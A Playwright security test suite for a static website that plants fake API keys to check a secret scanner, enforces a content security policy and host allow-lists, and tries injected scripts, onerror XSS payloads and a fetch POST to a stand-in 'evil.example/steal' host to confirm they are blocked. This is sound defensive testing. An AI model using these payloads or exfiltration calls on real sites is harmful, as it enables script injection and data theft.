import { test, expect } from '@playwright/test';
import { allPages, fileFor, read } from './site.js';
import { findSecrets, scan } from './secrets.js';

const files = [...allPages.map(fileFor), '404.html'];
const formService = 'https://api.web3forms.com';
const policy = (file) => `default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; font-src 'self'; connect-src ${file === 'index.html' ? formService : "'none'"}; form-action 'self'; base-uri 'none'`;
const linkedSites = ['www.champsentertainment.com', 'plan.champsentertainment.com', 'champsdj.com', 'champsdj.github.io', 'www.edcdiscordmusicnight.live', 'github.com'];

test('no secrets in any file or in the history', () => {
  expect(scan()).toEqual([]);
  expect(scan('--history')).toEqual([]);
});

test('the secret scan catches planted keys, whole or in pieces', () => {
  const id = ['0'.repeat(8), '1'.repeat(4), '2'.repeat(4), '3'.repeat(4), '4'.repeat(12)];
  const planted = [
    `<input name="${'access' + '_key'}" value="${id.join('-')}">`,
    `const k = ['${id.join("', '")}'].join('-')`,
    `const k = '${'ghp_' + 'a'.repeat(10)}' + '${'b'.repeat(26)}'`,
    'AKIA' + 'A'.repeat(16),
    'AIza' + 'b'.repeat(35),
    'sk-' + 'c'.repeat(30),
    `-----BEGIN ${'PRIVATE'} KEY-----`,
    'pass' + 'word: "' + 'd'.repeat(12) + '"',
  ];
  for (const text of planted) expect(findSecrets('form.js', text), text).not.toEqual([]);
  expect(findSecrets('.env', '')).not.toEqual([]);
  expect(findSecrets('index.html', read('form.js')), 'the form key belongs only in form.js').not.toEqual([]);
});

test('pages only contain scripts, links and code we put there', () => {
  for (const file of files) {
    const html = read(file);
    const scripts = [...html.matchAll(/<script\b[^>]*>/gi)].map((m) => m[0]).filter((s) => s !== '<script type="application/ld+json">');
    expect(scripts, file).toEqual(['<script src="/menu.js" defer>', ...(file === 'index.html' ? ['<script src="/form.js" defer>'] : [])]);
    expect(html, file).not.toMatch(/<(iframe|object|embed|base|style)\b|<[^>]+\s(on\w+|style|srcdoc|formaction)\s*=|(javascript|vbscript):|(href|src|action)="data:|http-equiv="refresh"/i);
    for (const [tag, url] of html.matchAll(/<(?:a|link|img|script|form|source)\b[^>]*?(?:href|src|action)="((?:https?:)?\/\/[^"]+)"[^>]*>/gi)) {
      const { protocol, hostname } = new URL(url, 'http://x');
      expect(protocol, `${file}: ${url}`).toBe('https:');
      expect(tag.startsWith('<a') ? linkedSites : ['matthewsburns.com'], `${file}: ${url}`).toContain(hostname);
      if (tag.includes('_blank')) expect(tag, file).toContain('noopener');
    }
  }
  for (const file of ['form.js', 'menu.js']) expect(read(file), file).not.toMatch(/innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function|\bimport\b|createElement/);
  for (const file of ['mark', 'bridge-dark', 'bridge-gold']) expect(read(`media/${file}.svg`), file).not.toMatch(/<script|foreignObject|<!ENTITY|\son\w+=|javascript:/i);
  expect(read('styles.css')).not.toMatch(/@import|url\(['"]?(https?:)?\/\//);
  expect(read('CNAME').trim()).toBe('matthewsburns.com');
  expect(files.concat('styles.css', 'form.js', 'menu.js').filter((f) => /[\u200B-\u200F\u202A-\u202E\u2060-\u2064\uFEFF]/.test(read(f))), 'hidden characters').toEqual([]);
});

test('every page has the content security policy, before anything loads', () => {
  for (const file of files) {
    const html = read(file);
    const tag = `<meta http-equiv="Content-Security-Policy" content="${policy(file)}">`;
    expect(html, file).toContain(tag);
    expect(html.indexOf(tag), file).toBeLessThan(html.search(/<(link|script)\b/));
  }
});

test('the browser blocks injected scripts and sending data elsewhere', async ({ page }) => {
  await page.route('https://evil.example/**', (route) => route.fulfill({ contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: 'window.hacked = true' }));
  await page.goto('/');
  const result = await page.evaluate(async () => {
    const blocked = [];
    document.addEventListener('securitypolicyviolation', (e) => blocked.push(e.effectiveDirective));
    const outside = document.createElement('script');
    outside.src = 'https://evil.example/x.js';
    const inline = document.createElement('script');
    inline.textContent = 'window.hacked = true';
    const image = document.createElement('div');
    image.innerHTML = '<img src="/nope.png" onerror="window.hacked = true">';
    document.body.append(outside, inline, image);
    const sent = await fetch('https://evil.example/steal', { method: 'POST', body: 'x' }).then(() => true, () => false);
    await new Promise((r) => setTimeout(r, 500));
    return { sent, hacked: window.hacked === true, blocked };
  });
  expect(result).toMatchObject({ sent: false, hacked: false });
  expect(result.blocked.join()).toMatch(/script-src-elem.*/);
  expect(result.blocked).toContain('script-src-attr');
  expect(result.blocked).toContain('connect-src');
});

test('nothing the browser receives contains a ready-made key, and nothing loads from other sites', async ({ page, baseURL }) => {
  const responses = [];
  const outside = [];
  page.on('request', (r) => r.url().startsWith(baseURL) || outside.push(r.url()));
  page.on('response', (r) => /html|javascript|css|svg/.test(r.headers()['content-type']) && responses.push(r));
  for (const path of [...allPages, '/404.html']) {
    responses.length = 0;
    await page.goto(path);
    for (const r of responses) expect(findSecrets(new URL(r.url()).pathname.slice(1), await r.text()), r.url()).toEqual([]);
    expect(findSecrets('page', await page.content()), path).toEqual([]);
  }
  expect(outside).toEqual([]);
});

test('code in the web address is never run or shown', async ({ page }) => {
  const attack = '<img src=x onerror=window.hacked=1>';
  for (const path of ['/', '/thanks/', '/nope']) {
    await page.goto(`${path}?q=${encodeURIComponent(attack)}#${encodeURIComponent(attack)}`);
    expect(await page.evaluate(() => window.hacked)).toBeUndefined();
    expect(await page.content()).not.toContain('onerror');
  }
});
